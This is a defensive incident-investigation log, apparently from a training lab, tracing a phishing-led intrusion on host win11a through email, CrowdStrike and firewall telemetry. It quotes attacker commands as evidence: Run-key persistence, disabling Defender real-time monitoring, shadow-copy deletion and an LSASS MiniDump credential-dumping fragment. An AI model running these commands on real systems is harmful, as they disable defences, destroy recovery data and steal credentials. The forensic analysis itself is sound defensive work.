# PKWork Investigation Log

## Case information

- **Analyst:** Mohsen Keshmiri
- **Investigation started:** 2026-12-15
- **Last updated:** 2026-12-16
- **Workspace:** `sentinel-lab-main-ws`
- **Portal time range:** Last 30 days
- **Incident title:** Multi-stage incident involving Privilege escalation on multiple endpoints
- **Starting entities:** `mirage`, `win11a`, `report.exe`
- **Part 1 status:** Evidence documented
- **Overall report status:** Draft; network, identity and cloud investigation remains
- **Evidence basis:** Queries Q01-Q12 and sanitized screenshots
- **Activity performed:** Read-only investigation; no containment or system changes

## Session 1 - Endpoint and email pivots

### Method

1. Selected the incident by title rather than relying on its changeable incident ID.
2. Searched CrowdStrike telemetry for `mirage`.
3. Deduplicated detections by `DetectionId`.
4. Ordered endpoint activity using `FirstBehavior`, not ingestion time.
5. Used a scoped cross-table search to pivot from `report.exe` to email telemetry.
6. Reviewed the full command-line evidence for persistence, credential access,
   defense evasion, collection and impact.
7. Preserved detection outcomes and uncertainties instead of treating every
   detection as proof of a successful attacker action.

### Query validation

| Query | Purpose                                     | Observed result                       |
| ----- | ------------------------------------------- | ------------------------------------- |
| Q01   | Broad CrowdStrike search for `mirage`       | 29 rows                               |
| Q02   | Full deduplicated endpoint records          | Used for detailed review              |
| Q03   | Compact timeline ordered by `FirstBehavior` | 29 detections                         |
| Q04   | Unscoped search lesson                      | Retained only as a commented example  |
| Q05   | Scoped search for `report.exe`              | 13 rows                               |
| Q06   | Count Q05 results by table                  | CrowdStrike 10; SEG 2; MailGuard365 1 |
| Q07   | Broad email pivot                           | Used to review email telemetry        |
| Q08   | Focused email fields                        | 4 rows, including clean messages      |
| Q09   | Defense-evasion records                     | 3 detections                          |
| Q10   | Collection records                          | 4 detections                          |
| Q11   | `vssadmin.exe` record                       | 1 detection                           |
| Q12   | Credential-access records                   | 7 detections                          |

## Evidence register

All event times in this register are portal-displayed `FirstBehavior` values on
2 June 2026 unless stated otherwise. Their timezone has not been established.

| Evidence ID | Event time                             | Source and entity                        | Finding - directly observed                                                                                               | Interpretation and limitation                                                                                                  | Supporting evidence                               |
| ----------- | -------------------------------------- | ---------------------------------------- | ------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------- |
| P1-E01      | N/A                                    | Defender incident; starting entities     | Documents the incident selected as the investigation starting point                                                       | Provides investigative context, not proof of every attack stage                                                                | `evidence/screenshots/P1-E01.png`                 |
| P1-E02      | 16:46:27-20:42:00                      | CrowdStrike; `mirage`                    | Q03 returned 29 detections covering execution, persistence, credential access, C2, defense evasion, collection and impact | Supports an endpoint activity sequence; individual success and dispositions still require review                               | Q01-Q03; `P1-Q01.png`, `P1-Q02.png`, `P1-Q03.png` |
| P1-E03      | N/A - query counts                     | Scoped search; `report.exe`              | 13 hits: CrowdStrike 10, SEG 2, MailGuard365 1                                                                            | Supports a pivot between endpoint and email telemetry; a filename match alone does not prove file identity or user interaction | Q05 and Q06 output                                |
| P1-E04      | Email event time not established       | SEG/MailGuard; `mirage` and `report.exe` | HR message failed SPF, DKIM and DMARC; verdict Phishing; confidence 92; action Allow; attachment `report.exe`             | Strong candidate for phishing delivery, but does not prove the recipient opened it or that it was the only possible source     | Q05, Q07 and Q08 output                           |
| P1-E05      | 19:54:00; 20:18:00; 20:27:36           | CrowdStrike; PowerShell on `win11a`      | Three commands intended to disable real-time monitoring                                                                   | Security-tool tampering activity; successful disabling is not established                                                      | Q09 output                                        |
| P1-E06      | 20:01:12; 20:14:24; 20:19:12; 20:40:48 | CrowdStrike; `xcopy.exe` on `win11a`     | Four commands targeting `.docx` files and identifying `C:\Temp\staging` as destination                                    | Consistent with document collection/staging; copied files and exfiltration are unknown                                         | Q10 output                                        |
| P1-E07      | 20:20:24                               | CrowdStrike; `vssadmin.exe` on `win11a`  | Command intended to delete all shadow copies without prompting                                                            | Possible recovery inhibition or ransomware preparation; deletion and encryption are not confirmed                              | Q11 output                                        |
| P1-E08      | 16:51:42-20:39:36; seven records       | CrowdStrike; `rundll32.exe` on `win11a`  | Seven detections labelled Credential Dumping via LSASS                                                                    | Repeated credential-theft activity; usable credentials and subsequent use remain unconfirmed                                   | Q12 output                                        |

## Key endpoint timeline

**Timestamp limitation:** These are `FirstBehavior` values exactly as displayed
by the portal on 2 June 2026. Other timestamp fields conflict with them, and
the timezone has not been established. The email is not assigned an invented
position in this chronology.

| Time     | Source      | Event                                                                                               | Interpretation                                            | Evidence        |
| -------- | ----------- | --------------------------------------------------------------------------------------------------- | --------------------------------------------------------- | --------------- |
| 16:46:27 | CrowdStrike | `report.exe` executed from `C:\Users\mirage\Downloads\report.exe` on `win11a`                       | Likely initial malicious execution                        | Q03/Q05; P1-E02 |
| 16:50:15 | CrowdStrike | `reg.exe` command recorded for the `UpdateSvc` HKCU Run key                                         | Attempt to establish user-level persistence               | Q03/Q05; P1-E02 |
| 16:51:42 | CrowdStrike | First LSASS credential-dumping detection                                                            | Credential-theft activity; successful acquisition unknown | Q12; P1-E08     |
| 17:18:42 | CrowdStrike | Outbound C2 detection involving `192.0.2.100:443`; command line references `update-service-cdn.xyz` | Possible attacker communication channel                   | Q03/Q05; P1-E02 |
| 19:54:00 | CrowdStrike | First PowerShell security-tool tamper detection                                                     | Attempt to impair real-time monitoring; success unknown   | Q09; P1-E05     |
| 20:01:12 | CrowdStrike | First `xcopy.exe` document-staging detection                                                        | Possible collection of documents for later use            | Q10; P1-E06     |
| 20:20:24 | CrowdStrike | Shadow-copy deletion command detected                                                               | Possible recovery inhibition or ransomware preparation    | Q11; P1-E07     |
| 20:42:00 | CrowdStrike | Last detection in the current Q03 sequence                                                          | End of reviewed telemetry, not necessarily the incident   | Q03; P1-E02     |

### Host-attribution limitation

The initial execution, persistence, initial C2 and all Q09-Q12 records reviewed
identify `win11a`. Q03 itself filters by username, not hostname. Therefore, any
remaining Q03 record must be checked individually before attributing it to
`win11a`.

## Email findings

### Primary HR message

| Field                     | Observed value                                       |
| ------------------------- | ---------------------------------------------------- |
| Sender                    | `hr-notifications@pkwork-hr.com`                     |
| Recipient                 | `mirage@pkwork.onmicrosoft.com`                      |
| Attachment                | `report.exe`                                         |
| SPF                       | Fail                                                 |
| DKIM                      | Fail                                                 |
| DMARC                     | Fail                                                 |
| Action                    | Allow                                                |
| Verdict                   | Phishing                                             |
| Threat confidence         | 92                                                   |
| Sender IP observed in Q05 | `198.51.100.42`                                      |
| URL observed in Q05       | `https://update-service-cdn.xyz/download/report.exe` |

The sender domain `pkwork-hr.com` is a lookalike compared with the lab's
legitimate `pkwork.onmicrosoft.com` domain. The failed authentication results,
phishing verdict, high confidence value and executable attachment make this a
strong suspicious-email candidate.

The gateway's Allow action records how the message was handled. It does not
prove that `mirage` opened the message or executed its attachment. A reliable
email event timestamp has not yet been established, so this message is not
placed ahead of the endpoint activity in the chronological timeline.

### Additional messages requiring context

- Q05 showed another allowed message to `mirage` from
  `finance-dept@malicious-infra.xyz`. It was classified as Phish with a
  confidence value of 85 and carried an attachment named `report.exe`.
- Q05 showed a message to `psharma@pkwork.onmicrosoft.com` from
  `it-support@pkwork-hr.com`. It was classified as Malicious with a confidence
  value of 97 and carried `report.exe`, but its action was **Hold**.
  Therefore, `psharma` is not currently a confirmed affected user.
- Q08 returned four records associated with `mirage`: the HR phishing message,
  a suspicious message from `security@pkwork-hr.com`, and two clean messages.
  Four query results do not mean four malicious emails.

### Evidence-based email conclusion

Email is strongly supported as a likely delivery path. The HR message is a
strong candidate for the lure examined in Part 1, particularly because its
attachment name matches the endpoint file and its URL contains
`update-service-cdn.xyz`, which also appears in the later C2 command line.

However, another allowed suspicious message to `mirage` also carried
`report.exe`. The current evidence therefore does not uniquely establish which
message, if any, `mirage` opened. The matching filename and domain support
correlation, but they do not prove user interaction.

## Part 1 homework

### 1. Did the attacker try to maintain access?

**Yes. An attempt to establish registry Run-key persistence was recorded.**

At 16:50:15, endpoint telemetry recorded the following command associated with
the initial `report.exe` process:

```text
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v UpdateSvc /t REG_SZ /d C:\Users\mirage\AppData\Local\Temp\svchost_update.exe /f

```

The command was intended to create the UpdateSvc value under mirage's HKCU
Run key. Its configured target was:

C:\Users\mirage\AppData\Local\Temp\svchost_update.exe

A program configured in this Run-key location can start when the user signs in.
This is consistent with MITRE ATT&CK T1547.001 - Registry Run Keys / Startup
Folder.

The evidence supports an attempt to establish user-level persistence. It does
not establish that the registry value remained present or that the target
program subsequently executed after another logon.

Evidence: Q02, Q03 and the full persistence record returned by Q05; P1-E02.

2. Did the attacker try to avoid detection?
   Yes. Three PowerShell security-tool tampering detections were recorded.

Q09 returned the following command in all three records:
Set-MpPreference -DisableRealtimeMonitoring $true

The command is intended to disable Microsoft Defender real-time monitoring. If
successful, it could reduce antivirus prevention and visibility, making later
malicious activity harder to detect or block.

The detections occurred at:

19:54:00
20:18:00
20:27:36
The first detection was labelled Blocked and Killed. The two later records
were Not Actioned and carried false_positive dispositions. Consequently,
the records support security-tool tampering activity, but they do not prove that
real-time monitoring was successfully disabled.

Continued CrowdStrike telemetry also means that we cannot claim all security
monitoring was lost.

Evidence: Q09; P1-E05.

Source classification: MITRE ATT&CK T1562 - Impair Defenses.

The distinction at the end is important: the commands were detected, but the available evidence does not confirm that Microsoft Defender was actually disabled.

### 3. Is there evidence of data being gathered or prepared?

**Yes. Four detections contain commands consistent with document collection and
local staging.**

Each Q10 record contained the following command:

```text
xcopy "C:\Users\*\Documents\*.docx" C:\Temp\staging
```

The detections occurred at:

- 20:01:12
- 20:14:24
- 20:19:12
- 20:40:48

The command targets Word documents matching `*.docx` across user Documents
folders and identifies `C:\Temp\staging` as the destination. This suggests an
interest in collecting documents, potentially across multiple user profiles.

The detections had different response outcomes, including **Blocked and Killed**,
**Detected**, and **Not Actioned**. Therefore, the command-line records do not
establish which files, if any, were successfully copied.

This activity is consistent with local data collection or staging. It could
precede data exfiltration or extortion, but no evidence reviewed in Part 1 proves
that information left the host. Separate network, file, or cloud evidence would
be required to establish exfiltration.

**Evidence:** Q10; P1-E06.

**Source classification:** MITRE ATT&CK **T1005 - Data from Local System**.

### 4. Does anything suggest a specific attack type or end goal?

**Yes. The shadow-copy command raises a strong hypothesis of recovery inhibition
or ransomware preparation, but ransomware is not confirmed.**

At 20:20:24, Q11 recorded the following command on `win11a`:

```text
vssadmin.exe delete shadows /all /quiet
```

This command is intended to delete all volume shadow copies without displaying
a confirmation prompt. Shadow copies can assist with file and system recovery.
Removing them can make recovery from destructive activity more difficult.

CrowdStrike classified the detection as **Ransomware Behavior** and mapped it to
**T1486 - Data Encrypted for Impact**. The command itself more directly describes
recovery inhibition, consistent with **T1490 - Inhibit System Recovery**. Both
the source classification and this analyst observation are retained.

The record was labelled **Detected**, without a process-kill action. That does
not prove the shadow-copy deletion completed. No evidence of mass file
encryption or a ransom note was established in Part 1.

The defensible conclusion is therefore:

- **Confirmed:** A shadow-copy deletion command was recorded.
- **Likely:** The activity was intended to inhibit recovery or prepare for a
  destructive attack.
- **Unknown:** Whether shadow copies were deleted and whether ransomware
  encryption subsequently occurred.

**Evidence:** Q11; P1-E07.

### Additional credential-access finding

Q12 returned **seven detections** labelled **Credential Dumping via LSASS**.
All seven records reviewed identify `mirage` and `win11a`.

The detections occurred at:

- 16:51:42
- 19:43:12
- 20:08:24
- 20:09:36
- 20:10:48
- 20:21:36
- 20:39:36

Each record contained the following command-line fragment:

```text
rundll32.exe comsvcs.dll MiniDump
```

`rundll32.exe` and `comsvcs.dll` are legitimate Windows components. Their
presence alone is not malicious. In this context, however, CrowdStrike
identified their use as LSASS credential-dumping activity.

The `MiniDump` functionality can be abused to create a process memory dump.
LSASS is a valuable target because its memory can contain authentication
material. The recorded fragment does not provide enough information to identify
a dump destination or confirm that a usable dump was created.

The response outcomes and dispositions were not consistent across the seven
records. They included **Detected**, **Blocked and Killed**, **Not Actioned**,
and **Killed Process**. One record carried a `false_positive` disposition, while
others were labelled `true_positive`, `new`, or `in_progress`.

The defensible conclusion is therefore:

- **Confirmed:** Seven CrowdStrike records contain LSASS credential-dumping
  detections and the recorded `rundll32.exe` command-line fragment.
- **Likely:** The activity represents repeated credential-theft attempts or
  behavior associated with credential theft.
- **Unknown:** Whether a usable LSASS dump was created, whether credentials were
  recovered, and whether any credentials were subsequently used.

A process being blocked or killed also does not, by itself, prove that no
credential material was accessed before the response action.

**Evidence:** Q12; P1-E08.

**Source classifications:** MITRE ATT&CK **T1003/T1003.001 - OS Credential
Dumping / LSASS Memory**, as recorded in the detections.

## Indicators and current scope

### Relevant entities

| Entity                                 | Type                | Current status                                          | Reason for inclusion                                                       |
| -------------------------------------- | ------------------- | ------------------------------------------------------- | -------------------------------------------------------------------------- |
| `mirage`                               | User                | Relevant user; account compromise not fully established | Recipient of suspicious email and username in endpoint detections          |
| `win11a`                               | Host                | Verified telemetry host; impact under investigation     | Host in the initial execution, persistence, initial C2 and Q09-Q12 records |
| `10.0.1.50`                            | Internal IP address | Verified host indicator                                 | Local IP recorded for `win11a`                                             |
| `report.exe`                           | Filename            | Suspicious indicator                                    | Appears in endpoint and email telemetry                                    |
| `C:\Users\mirage\Downloads\report.exe` | File path           | Initial execution path                                  | Recorded in the initial execution detection                                |
| `UpdateSvc`                            | Registry value name | Persistence attempt recorded                            | Value named in the Run-key command                                         |
| `svchost_update.exe`                   | Filename            | Persistence target requiring validation                 | Target configured by the Run-key command                                   |
| `pkwork-hr.com`                        | Domain              | Suspicious sender domain                                | Lookalike domain used by suspicious messages                               |
| `198.51.100.42`                        | IP address          | Sender IP requiring correlation                         | Observed in suspicious email records; not an attribution by itself         |
| `update-service-cdn.xyz`               | Domain              | Indicator requiring network validation                  | Appears in an email URL and C2 command line                                |
| `192.0.2.100:443`                      | Network destination | Recorded C2 destination                                 | Destination in the outbound endpoint detection                             |
| `C:\Temp\staging`                      | Directory           | Intended staging destination; contents unknown          | Destination in the `xcopy.exe` commands                                    |

These entries describe their current investigative status. They are not, by
themselves, authorization to block infrastructure or evidence of real-world
attribution.

### Candidate entities not yet in the affected scope

Q05 also mentions the users `jliu`, `spatel`, `aturner` and `ceo`, together
with hosts including `it-ws01`, `win11c`, `dev-ws01` and `win11b`. These remain
**candidate entities only**.

Some associated detections have differing dispositions, including
`false_positive`. Their relationship to the selected multi-stage incident must
be validated before they are described as compromised or affected.

The message addressed to `psharma@pkwork.onmicrosoft.com` had a **Hold** action.
This does not establish delivery, attachment execution or compromise, so
`psharma` is not currently included in the affected-user scope.

## End-of-session status

Part 1 endpoint and email evidence collection is complete. The overall incident
investigation remains open pending network, identity and cloud analysis.

The combined endpoint and email evidence supports a likely phishing-led
intrusion involving `mirage` and `win11a`. The endpoint sequence includes
initial `report.exe` execution, registry Run-key persistence activity, repeated
LSASS credential-dumping detections, outbound command-and-control activity,
security-tool tampering, commands consistent with document staging, and a
shadow-copy deletion command.

The email evidence identifies a likely delivery path but does not uniquely
establish which allowed suspicious message `mirage` opened. The HR message is a
strong candidate because of its lookalike sender domain, failed authentication
checks, phishing verdict, executable attachment and related domain indicator.
However, another allowed suspicious message to `mirage` also carried
`report.exe`.

Successful credential theft or use, persistence after a later logon, disabling
of real-time monitoring, completion of document staging, data exfiltration,
shadow-copy deletion and file encryption remain unconfirmed.

At this stage, the most defensible assessment is:

- **Confirmed:** The recorded email properties, endpoint detections, command
  lines, host associations and outbound connection detection.
- **Likely:** A phishing-led intrusion with attempted persistence, credential
  theft, defense evasion, data collection and recovery inhibition.
- **Unknown:** The completed attacker outcomes, final objective and full
  organizational impact.

## Open questions

### Initial access and email

- Which allowed suspicious email, if any, did `mirage` open?
- Can a reliable email event timestamp be established?
- Why did the email gateway allow the suspicious messages?
- Are there other recipients or messages associated with the same campaign?

### Credential access and persistence

- Were usable credentials obtained from `win11a`?
- Were any credentials subsequently used to access other systems or services?
- Did the `UpdateSvc` registry value remain present?
- Did `svchost_update.exe` execute following a later logon?

### Defense evasion and collection

- Was Microsoft Defender real-time monitoring successfully changed on `win11a`?
- Which documents, if any, were copied into `C:\Temp\staging`?
- Did any staged data leave the host?
- Can the differing detection outcomes and dispositions be reconciled?

### Impact and network activity

- Did the outbound C2 activity result in additional commands or payload delivery?
- Did `update-service-cdn.xyz` resolve to `192.0.2.100`, or is that relationship
  only suggested by the associated detection records?
- Did other hosts communicate with the same infrastructure?
- Did the shadow-copy deletion command complete?
- Is there evidence of file encryption, a ransom note or another impact?

### Scope and evidence quality

- Are the additional users and hosts identified by Q05 genuinely affected?
- Can the conflicting timestamp fields be explained using source documentation
  or additional lab evidence?
- Which remaining Q03 records require individual hostname validation?

## Data-quality and evidence-handling notes

### Timestamp handling

- The endpoint timeline uses `FirstBehavior` exactly as displayed by the portal.
- The displayed event date is 2 June 2026, but the timezone has not been
  established.
- Q05 exposed other timestamp fields that do not agree with `FirstBehavior`.
- `TimeGenerated`, raw behavior timestamps and `FirstBehavior` must not be mixed
  into one chronology without validation.
- The email event time has not been reliably established, so the email is not
  assigned an invented position in the endpoint chronology.
- The final Q03 event marks the end of the reviewed result set, not necessarily
  the end of the incident.

### Detection interpretation

- A detection records observed or suspected activity. It does not automatically
  prove that the attacker action completed successfully.
- Detection outcomes and dispositions vary across the records and must be
  retained in the analysis.
- Labels such as `true_positive`, `false_positive`, `new` and `in_progress`
  describe detection handling or assessment; they are not interchangeable with
  proof of technical success.
- A process being blocked or killed does not, by itself, prove that no earlier
  stage of the activity completed.
- The repeated command lines and detection types support an activity sequence,
  but duplicate or related detections must not automatically be described as
  separate successful attacker actions.

### Host attribution

- Q03 filters by `UserName == "mirage"`, not by hostname.
- The initial execution, persistence, initial C2 and all Q09-Q12 records
  reviewed identify `win11a`.
- Any other Q03 record must be checked individually before its activity is
  attributed to `win11a`.
- Other users and hosts returned by Q05 remain candidate entities until their
  relationship to the selected incident is validated.

### File and network indicators

- The repeated SHA-256 value beginning `e3b0c442...` is the well-known hash of
  empty input. It is treated as a lab-data artifact, not a reliable real-world
  malware fingerprint.
- A matching filename supports correlation but does not independently prove
  that two records refer to identical file content.
- The lab IP addresses and domains are investigative indicators, not evidence
  of real-world attribution.
- The sender IP `198.51.100.42` requires additional correlation before any
  broader conclusion or blocking recommendation is made.
- The command-line reference to `update-service-cdn.xyz` and the connection to
  `192.0.2.100:443` appear in associated telemetry, but separate DNS evidence
  is required to confirm name resolution.

### Evidence storage and publication

- Only sanitized screenshots intended for publication are stored in
  `evidence/screenshots/`.
- Unsanitized exports and unrelated review files belong in `evidence/raw/`.
- The `evidence/raw/` directory is excluded from Git by `.gitignore`.
- Commands quoted in this log are evidence only and must not be executed.
- The investigation was read-only. No incident containment, account changes,
  registry changes or security-control changes were performed.
- Unknown local files must be inspected before deletion and must not be staged
  with `git add .`.

## Next steps

### 1. Validate the network activity

Correlate the outbound detection involving `10.0.1.50` and `192.0.2.100:443`
with available firewall, proxy, DNS and other network telemetry.

**Reason:** Independent network evidence may confirm the destination, timing,
frequency and other hosts involved. It may also help determine whether the
connection supported command and control, payload delivery or data transfer.

### 2. Investigate `update-service-cdn.xyz`

Search for the domain in relevant DNS, proxy, endpoint and email telemetry.

**Reason:** The domain appears in both an email URL and a C2 command line. The
investigation must determine whether this represents a meaningful relationship
without assuming that the domain necessarily resolved to `192.0.2.100`.

### 3. Examine possible data exfiltration

Look for outbound transfers associated with `win11a`, the recorded C2
infrastructure and the period following the document-staging detections.

**Reason:** The `xcopy.exe` commands suggest intended collection or staging,
but they do not establish which files were copied or whether information left
the environment. Data volume alone would not prove exfiltration; destination,
process and content context would also matter.

### 4. Review identity activity

Examine sign-ins, authentication anomalies, account changes and possible use of
credentials associated with `mirage` and other potentially exposed accounts.

**Reason:** LSASS credential-dumping detections do not establish that usable
credentials were recovered or subsequently used. Identity telemetry is needed
to test that hypothesis.

### 5. Validate additional affected entities

Review the other users and hosts returned by Q05 and determine whether their
activity is connected to the selected multi-stage incident.

**Reason:** A scoped search may return unrelated detections or records with
differing dispositions. Affected scope must be based on validated relationships,
not merely on a shared filename.

### 6. Investigate persistence, defense evasion and impact

Determine whether:

- The `UpdateSvc` registry value existed or subsequently executed.
- `svchost_update.exe` existed or ran.
- Microsoft Defender real-time protection was actually changed.
- Documents were present in `C:\Temp\staging`.
- Shadow-copy deletion completed.
- File encryption, ransom notes or other impact occurred.

**Reason:** These checks would help distinguish attempted actions from completed
attacker outcomes.

### 7. Continue the multi-stage incident investigation

Continue the same incident into network, identity and cloud telemetry, updating
the timeline and scope as independent evidence becomes available.

**Reason:** Part 1 explains the endpoint and email portion of the case. It does
not yet establish the full attack path, all affected resources or the final
organizational impact.

### P2-E01 — Scoped host search across endpoint and firewall sources (Q15)

- **Evidence source:** Scoped search in `CommonSecurityLog` and `CrowdStrikeDetections` for the string `10.0.1.50`.
- **Observed result:** `CrowdStrikeDetections` returned 29 matching records, and `CommonSecurityLog` returned 149 matching records.
- **Query-design context:** Q14 demonstrated that an unscoped `search "10.0.1.50"` was unsuitable and returned a query-execution error. Q15 restricted the search to the two relevant tables.
- **Interpretation:** Both endpoint and firewall telemetry contained the investigated host IP, supporting the use of those sources for subsequent endpoint/network corroboration.
- **Match limitation:** The query searched for a string and did not establish the field containing each match. It does not independently prove compromise, maliciousness, host ownership, or that every record describes the same network activity.
- **Count limitation:** The 29 and 149 values are record-match counts, not unique security events, network sessions, or attacker actions.
- **Screenshot:** `evidence/screenshots/P2-E01-scoped-host-search.png`.

### P2-E02 — Traffic by destination and firewall action (Q16)

- **Evidence source:** `CommonSecurityLog`, filtered to `SourceIP == "10.0.1.50"` and summarized by `DestinationIP` and `DeviceAction`.
- **Observed result:** The query returned 89 destination/action groups. These groups are not 89 network connections or unique sessions.
- **Suspected C2 destination:** `192.0.2.100` had 17 records with `DeviceAction = allow` and a sent-volume field of 178714.3, plus one separate record with `DeviceAction = alert` and a sent-volume field of 2.0.
- **Unit clarification:** Q16 divided `SentBytes` by 1024.0. Although its output column was named `KB`, the value strictly represents KiB. The allowed total of 178714.3 KiB is approximately 174.5 MiB or 183.0 decimal MB.
- **Other notable allowed traffic:** Two records were reported for each of `198.51.100.42`, `10.0.1.1`, and `203.0.113.77`, with substantially smaller sent-volume values. Their business purpose and security significance remain unclassified.
- **Denied internal traffic:** `10.0.1.200` accounted for 25 denied records. Numerous other `10.0.1.x` destinations had denied records, including four for `10.0.1.245` and multiple destinations with one or two records each.
- **Interpretation:** The substantial allowed outbound volume to `192.0.2.100`, together with the Part 1 endpoint C2 detection, strengthens concern about C2 and possible data exfiltration. The broadly distributed denied internal traffic is consistent with reconnaissance or scanning-like behavior.
- **Outcome limitation:** Sent-byte totals do not reveal transferred content, prove inclusion of staged documents, establish attacker receipt, or confirm transfer completion. The separate alert must not be counted as another successful allowed connection.
- **Scanning limitation:** Q16 did not establish destination-port breadth, timing, open services, scan methodology, or scan intent. Those questions required Q17 and further validation.
- **Duplicate handling:** The student supplied the same Q16 output twice. It was analyzed and documented only once; no counts were doubled.
- **Exfiltration assessment at this stage:** Suspected but not proven. Approximately 183.0 decimal MB of allowed outbound traffic was reported to the suspected C2 destination, but content, receipt, and completion remained unknown.
- **Next step:** Measure destination-port and destination-host breadth, then inspect the separate firewall alert's activity and message fields.
- **Screenshot:** `evidence/screenshots/P2-E02-traffic-by-destination.png`.

### P2-E03 — Destination-port and host breadth (Q17)

- **Evidence source:** `CommonSecurityLog`, filtered to `SourceIP == "10.0.1.50"`.
- **Observed result:** Q17 returned `Ports = 124` and `Hosts = 87`.
- **Measurement meaning:** `dcount(DestinationPort)` estimated 124 distinct destination ports, and `dcount(DestinationIP)` estimated 87 distinct destination IP addresses.
- **Interpretation:** The breadth of destination ports and addresses, together with Q16's broadly distributed denied internal traffic, is consistent with reconnaissance or scanning-like activity associated with `win11a` / `10.0.1.50`.
- **Scope limitation:** Q17 measured all matching traffic from the source, including allowed C2 traffic and other external traffic. It was not restricted to denied or scanning-only records.
- **Not established:** These results do not prove that 124 ports were open, that 87 hosts were compromised, that every destination was malicious, or that lateral movement succeeded.
- **Current assessment:** Broad network reconnaissance is a supported hypothesis, but its timing, methodology, targeted services, and successful outcomes require further validation.
- **Exfiltration status:** Unchanged—suspected because of the substantial allowed sent-byte volume to `192.0.2.100`, but the content, receipt, and completion of any transfer remain unconfirmed.
- **Next step:** Inspect the separate firewall alert involving `192.0.2.100` to determine its recorded activity and message.
- **Screenshot:** `evidence/screenshots/P2-E03-traffic-breadth.png`.

### P2-E04 — Firewall spyware/C2 alert (Q18)

- **Evidence source:** `CommonSecurityLog`, filtered to source `10.0.1.50` and `DeviceAction == "alert"`.
- **Observed result:** One record was returned.
- **Displayed event time:** Dec 5, 2026 7:17:50 PM (`TimeGenerated`; portal timezone unconfirmed).
- **Destination:** `192.0.2.100`.
- **Activity:** `spyware`.
- **Message:** `C2.Beacon.DNS`.
- **Interpretation:** The firewall classified activity involving `10.0.1.50` and `192.0.2.100` as spyware-related C2 beacon activity. Together with the Part 1 endpoint C2 detections and Q16's allowed traffic to the same destination, this strengthens the assessment that `192.0.2.100` was a C2 destination associated with the suspicious endpoint activity.
- **Action limitation:** The firewall action was `alert`, not `deny` or `block`. This alert must not be counted as another allowed connection or used as evidence that the communication was prevented.
- **Protocol limitation:** `C2.Beacon.DNS` is the recorded detection message. It does not by itself establish the complete C2 transport or prove DNS-based exfiltration.
- **Timestamp limitation:** This `CommonSecurityLog TimeGenerated` value must not be merged uncritically with Part 1's CrowdStrike `FirstBehavior` timeline. The displayed dates differ, and the relationship between the records has not been established.
- **Not established:** The alert does not prove a malware family, successful exfiltration, transfer content, attacker receipt, or transfer completion.
- **Current exfiltration assessment:** Suspected but not proven. The 17 allowed records and substantial sent-byte total to `192.0.2.100` remain the main basis for concern.
- **Next step:** Summarize traffic to `192.0.2.100` by action, activity, and message to compare the alert with the allowed-traffic records.
- **Screenshot:** `evidence/screenshots/P2-E04-firewall-c2-alert.png`.

### P2-E05 — Detailed traffic summary for 192.0.2.100 (Q19)

- **Evidence source:** `CommonSecurityLog`, filtered to `SourceIP == "10.0.1.50"` and `DestinationIP == "192.0.2.100"`.
- **Observed result:** Two summary groups were returned.
- **Allowed traffic:** `DeviceAction = allow`, `Activity = end`, no displayed `Message`, 17 records, and 183.0 decimal MB of reported sent volume.
- **Alert traffic:** `DeviceAction = alert`, `Activity = spyware`, `Message = C2.Beacon.DNS`, 1 record, and 0.0 MB after rounding.
- **Reconciliation:** The 17 allowed records plus one alert equal the 18 destination/action records identified in Q16. The allowed volume of 183.0 decimal MB is consistent with Q16's 178714.3 KiB after unit conversion and rounding.
- **Alert rounding:** The alert's displayed 0.0 MB does not necessarily mean zero bytes. Q16 reported approximately 2.0 KiB for that group, which rounds to 0.0 decimal MB at one decimal place.
- **Interpretation:** The firewall permitted substantial outbound traffic to a destination separately associated with a spyware/C2-beacon alert. This strengthens concern about C2 and possible data exfiltration.
- **Classification limitation:** The allowed records had `Activity = end` and no displayed C2 message. They must not be described as individually classified as spyware or C2.
- **Completion limitation:** `Activity = end` does not establish successful exfiltration, attacker receipt, transfer completeness, or permanent termination of C2 activity.
- **Content limitation:** The query does not identify transmitted files, data content, or whether staged documents were included.
- **Current exfiltration assessment:** Suspected but not proven. Approximately 183.0 MB of allowed outbound traffic was reported, but its content, receipt, and completion remain unknown.
- **Next step:** Corroborate C2 activity in CrowdStrike endpoint telemetry and summarize it by filename.
- **Screenshot:** `evidence/screenshots/P2-E05-c2-traffic-summary.png`.

### P2-E06 — CrowdStrike C2 detections by filename (Q20)

- **Evidence source:** `CrowdStrikeDetections`, filtered to `UserName =~ "mirage"` and `Tactic == "Command and Control"`.
- **Observed result:** Two filename groups were returned: `report.exe` with 1 detection record and `svchost.exe` with 6 detection records.
- **Total:** Seven CrowdStrike C2 detection records, not seven necessarily unique processes, connections, or C2 sessions.
- **Part 1 comparison:** This distribution is consistent with the previously reviewed Q03 C2 detections: one `report.exe` detection and six later `svchost.exe` detections.
- **Interpretation:** The endpoint telemetry complements the firewall evidence and supports C2 activity associated with the investigated user. It does not independently correlate each endpoint detection with a particular firewall record.
- **Hostname limitation:** Q20 filtered by username and did not return hostname values. It must not independently be used to assign every summarized detection to `win11a`.
- **Filename limitation:** `svchost.exe` is a legitimate Windows executable name. Its relevance comes from the detection context, not the filename alone. Process injection, replacement, renaming, and process lineage were not established.
- **Artifact distinction:** `svchost.exe` must not be conflated with the separate persistence artifact `svchost_update.exe`.
- **Network-count limitation:** The seven endpoint detections must not be equated with, or added to, the 17 allowed firewall records and one alert as though they were unique non-overlapping C2 events.
- **Exfiltration assessment:** Unchanged—possible exfiltration remains a serious concern because of allowed outbound volume to `192.0.2.100`, but content, attacker receipt, and completion remain unknown.
- **Next step:** Summarize all CrowdStrike activity associated with `mirage` by tactic and filename to place the C2 detections within the wider endpoint sequence.
- **Screenshot:** `evidence/screenshots/P2-E06-endpoint-c2-by-filename.png`.

### P2-E07 — CrowdStrike detection overview by tactic and filename (Q21)

- **Evidence source:** `CrowdStrikeDetections`, filtered to `UserName =~ "mirage"`.
- **Observed result:** Nine tactic/filename groups containing 29 detection records in total.

| Tactic              | Filename         | Records |
| ------------------- | ---------------- | ------: |
| Credential Access   | `rundll32.exe`   |       7 |
| Command and Control | `svchost.exe`    |       6 |
| Collection          | `xcopy.exe`      |       4 |
| Defense Evasion     | `powershell.exe` |       3 |
| Execution           | `report.exe`     |       3 |
| Execution           | `powershell.exe` |       3 |
| Command and Control | `report.exe`     |       1 |
| Impact              | `vssadmin.exe`   |       1 |
| Persistence         | `reg.exe`        |       1 |

